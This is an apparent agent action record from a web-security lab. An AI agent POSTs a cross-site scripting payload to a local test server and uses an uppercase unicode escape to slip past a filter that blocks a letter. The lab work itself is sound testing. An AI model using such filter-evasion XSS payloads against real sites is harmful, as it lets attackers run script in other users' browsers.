# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"服务端还禁字母 c（来自 \\\\u 转义序列）；改为全大写 ESCAPE 序列 \\\\u0061（JS 中 \\\\U 无效但 Flask 端可能不区分），先试 \\\\U 形式","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"name":"\";\\U0061lert`XSS`;//"},"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32775/page"},"identifier":"post_xss_uppercase_escape"}
```

